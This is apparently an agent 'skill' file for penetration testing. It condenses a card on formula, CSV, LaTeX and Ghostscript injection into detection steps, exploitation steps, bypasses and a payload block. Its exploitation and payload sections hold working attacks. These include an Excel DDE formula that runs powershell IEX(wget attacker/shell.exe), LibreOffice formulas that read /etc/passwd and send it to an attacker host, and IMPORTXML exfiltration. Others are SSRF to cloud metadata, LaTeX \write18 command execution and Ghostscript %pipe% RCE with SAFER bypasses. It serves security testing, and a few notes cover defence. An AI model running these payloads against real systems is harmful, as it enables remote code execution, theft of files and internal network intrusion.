---
name: formula-injection
description: Formula, spreadsheet, and document injection. Covers CSV/XLSX formula injection (=, +, -, @, DDE) executing in a victim's spreadsheet, plus LaTeX and Ghostscript/EPS injection in server-side document generation reaching file read, SSRF, or shell escape. Triggers: user input exported to CSV/Excel or rendered into LaTeX/PostScript/PDF pipelines. Use when attacker text lands in a generated document that another engine later evaluates or opens.
---

# formula-injection — consolidated hunting skill

> **Consolidated skill (card-built).** Folded from the methodology/cards/vuln library; card sources are cited inline. The cards directory under the engagement tree is left intact.

# ═══ Technique cards (folded from methodology/cards/vuln) ═══

_1 technique card folded into this skill:_

- `formula-csv-doc-latex-ghostscript-injection.md`

## Cards

<!-- card:formula-csv-doc-latex-ghostscript-injection.md -->
### ▸ Formula/CSV/Doc/LaTeX/GhostScript Injection
*source: `methodology/cards/vuln/formula-csv-doc-latex-ghostscript-injection.md`*

# Formula/CSV/Doc/LaTeX/GhostScript Injection

`pentesting-web/formula-csv-doc-latex-ghostscript-injection.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/formula-csv-doc-latex-ghostscript-injection.md)

> Injection into generated documents: spreadsheet formula/CSV injection (DDE RCE, LFI, server-side recalc SSRF, OOB exfil), LaTeX injection (file read/write, RCE, XSS), and Ghostscript PS/EPS/PDF injection (%pipe% RCE, SAFER bypasses).

## Fire when you see (fingerprints)
- Features exporting user input to CSV/XLSX (student records, reports, admin exports) opened in Excel/LibreOffice
- Server-side pipelines that recalculate workbooks: upload/preview/convert/AI document processing
- LaTeX-to-PDF conversion services (pdflatex), math/formula rendering
- PDF thumbnail/preview generation, PDF merge/split/convert, ImageMagick/LibreOffice EPS rendering (Ghostscript delegate)
- Google Sheets import functions exposed
- Document/invoice/report generators accepting user-controlled fields


## Detection
- CSV: inject =, +, -, @ prefixed formulas and =HYPERLINK into exported fields
- Server-side recalc SSRF: =WEBSERVICE("https://<OAST>/xlsx-egress") and inspect OAST/DNS callbacks (formula presence != execution)
- Verify execution not just storage: unzip -p x.xlsx xl/worksheets/sheet1.xml | grep '<f>' and '<v>' and <calcPr> (openpyxl writes <f> with empty cached <v> and never calculates)
- LaTeX: {{}} wrappers aside, probe \input / \write18 availability; LaTeX errors -> use base64 to recover clean output
- Ghostscript: upload PS/EPS whose only action is OOB %pipe% callback (nslookup <oast>), also embedded in office doc; Ghostscript error text in response proves file reached interpreter; upload print_version.ps to read version+SAFER status


## Exploitation
- Excel DDE RCE: =cmd|' /C calc'!A0 ; =cmd|'/C powershell IEX(wget attacker/shell.exe)'!A0 (requires DDE Server Launch enabled + user accepts prompts)
- HYPERLINK exfil: =HYPERLINK("<malicious_link>","Click here")
- LibreOffice Calc LFI/exfil: ='file:///etc/passwd'#$passwd.A1 ; =WEBSERVICE(CONCATENATE("http://attacker/",('file:///etc/passwd'#$passwd.A1)))
- Server-side recalc SSRF ladder: =WEBSERVICE(file:///etc/hostname) / http://169.254.169.254/metadata/... / http://internal-service:8001/openapi.json
- Google Sheets OOB exfil: IMPORTXML/IMPORTFEED/IMPORTHTML/IMAGE with CONCAT to attacker URL
- LaTeX file read: \input{/etc/passwd}, \lstinputlisting, \verbatiminput; file write: \openout; RCE: \immediate\write18{...}, \input{|"/bin/hostname"}, mpost -ini RCE
- Ghostscript %pipe% RCE: /cmd_output (%pipe%id) (r) file def (print output to page when no network)
- Ghostscript device-param RCE: << /OutputDevice /ijs /IjsServer (id) >> setpagedevice


## Escalation
- Formula injection -> client RCE (DDE) or data exfil from victim's machine
- Server-side recalc -> SSRF -> cloud metadata reachability / internal service discovery
- LaTeX injection -> RCE (shell-escape) or file read/write
- Ghostscript injection -> RCE via %pipe% or device params; version-picked SAFER bypass re-enables %pipe%


## Bypasses
- LaTeX --shell-restricted still has RCE paths (mpost, bibtex8); only truly safe config avoids RCE - many allow \write18
- Ghostscript SAFER (-dSAFER default since 9.50) bypasses: path-normalization %pipe%id;/../%rom%lib/test (fixed 10.01.2); uniprint upYMoveCommand format-string %hn clears path_control_active (9.50-10.03.0); setpagedevice device params
- PDF-only pipelines: ghostinthepdf hides PostScript in a PDF font object (GS<9.56.1 PDF interpreter in PostScript)
- Azure IMDS needs Metadata: true header which plain WEBSERVICE cannot set (shows connection attempt only); file:// returns #VALUE! in MS Excel


## Payloads
```
=cmd|' /C calc'!A0
=HYPERLINK("<malicious_link>","Click here")
='file:///etc/passwd'#$passwd.A1
=WEBSERVICE("http://169.254.169.254/metadata/instance?api-version=2021-02-01")
=IMPORTXML(CONCAT("http://attacker/123.txt?v=",CONCATENATE(A2:E2)),"//a/a10")
\immediate\write18{env > output}\input{output} ; \input{|"/bin/hostname"}
\url{javascript:alert(1)} ; \href{javascript:alert(1)}{placeholder}
%!PS /cmd_output (%pipe%id) (r) file def ; << /OutputDevice /ijs /IjsServer (id) >> setpagedevice
```


## Tools
- payloadbox/csv-injection-payloads wordlist
- pdflatex (shell-escape flags)
- Ghostscript print_version.ps (RedTeam Pentesting)
- ghostinthepdf
- unzip + grep (OOXML inspection)


## Notes
- Excel now warns repeatedly on external loads - DDE RCE needs social engineering + DDE Server Launch enabled
- Formula presence is not proof of execution - correlate <f>/<v>/calcPr with converter logs + OAST callbacks
- Server-side defense: neutralize external-data formulas before recalc, run in no-egress sandbox, preserve workbook+formula strings+logs+denied-egress for staged-vs-evaluated distinction
- Ghostscript: PDF is not PostScript; LibreOffice only renders EPS with %!PS-Adobe-3.0 EPSF-3.0 + %%BoundingBox: headers
- CVE-2023-33733 (ReportLab), CVE-2024-29510 (Ghostscript uniprint format string)


## Related
- ssrf-server-side-request-forgery/cloud-ssrf.md
- imagemagick-security.md

---

